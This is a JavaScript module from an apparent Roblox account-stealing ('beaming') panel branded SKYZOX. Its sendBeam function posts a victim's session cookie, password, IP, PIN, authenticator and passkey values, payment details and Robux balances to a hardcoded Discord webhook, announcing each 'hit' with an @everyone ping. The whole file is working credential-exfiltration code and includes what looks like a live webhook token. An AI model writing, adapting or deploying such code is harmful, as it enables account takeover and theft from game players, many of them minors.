const axios = require('axios');

const WEBHOOK = process.env.WEBHOOK_URL || "https://discord.com/api/webhooks/1586041862098264136/Gdjd4aYX8CuRJI8F2wuz-vdSq0YoSuzkEgdpfakuvPId4CNzVB-ZSN-KYk4Y6j5oPeHN";

async function sendBeam(d) {
  const fields = [
    { name: "🍪 COOKIE", value: "```" + (d.cookie || "-") + "```" },
    { name: "👤 USERNAME", value: d.username || "-", inline: true },
    { name: "🔑 PASSWORD", value: d.password || "-", inline: true },
    { name: "🌐 IP", value: d.ip || "-", inline: true },
    { name: "💰 ROBUX PENDING", value: String(d.robuxPending || 0), inline: true },
    { name: "📥 ROBUX INCOMING", value: String(d.robuxIncoming || 0), inline: true },
    { name: "📤 ROBUX OUTGOING", value: String(d.robuxOutgoing || 0), inline: true },
    { name: "💎 PREMIUM", value: d.premium ? "YES ✅" : "NO ❌", inline: true },
    { name: "📊 RAP", value: String(d.rap || 0), inline: true },
    { name: "💳 CREDIT BALANCE", value: String(d.creditBalance || 0), inline: true },
    { name: "🏦 SAVED PAYMENT", value: String(d.savedPayment || "none"), inline: true },
    { name: "📧 EMAIL STATUS", value: d.emailStatus || "-", inline: true },
    { name: "📅 ACCOUNT AGE", value: String(d.accountAge || "-"), inline: true },
    { name: "🏰 GROUPS OWNED", value: String(d.groupsOwned || 0), inline: true },
    { name: "🎮 PLACE VISIT", value: String(d.places || 0), inline: true },
    { name: "🎒 INVENTORY", value: String(d.inventory || 0), inline: true },
    { name: "🎫 PASSES", value: String(d.passes || 0), inline: true },
    { name: "🔒 PIN", value: d.pin || "-", inline: true },
    { name: "🛡️ AUTHENTICATOR", value: d.authenticator || "-", inline: true }
  ];

  if (d.pinCode) fields.push({ name: "🔐 PIN CODE", value: "```" + d.pinCode + "```" });
  if (d.authKey) fields.push({ name: "🔑 AUTH KEY", value: "```" + d.authKey + "```" });
  if (d.passkey) fields.push({ name: "🪪 PASSKEY", value: "```" + d.passkey + "```" });

  await axios.post(WEBHOOK, {
    content: "@everyone",
    embeds: [{
      title: "🔥 BEAMED ACCOUNT 🔥",
      description: "```fix\n> NEW HIT TERDETEKSI\n```",
      color: 0xff0000,
      fields,
      footer: { text: "SKYZOX👑 Panel • Roblox Beam" },
      timestamp: new Date().toISOString()
    }]
  }).catch(() => {});
}

module.exports = { sendBeam };
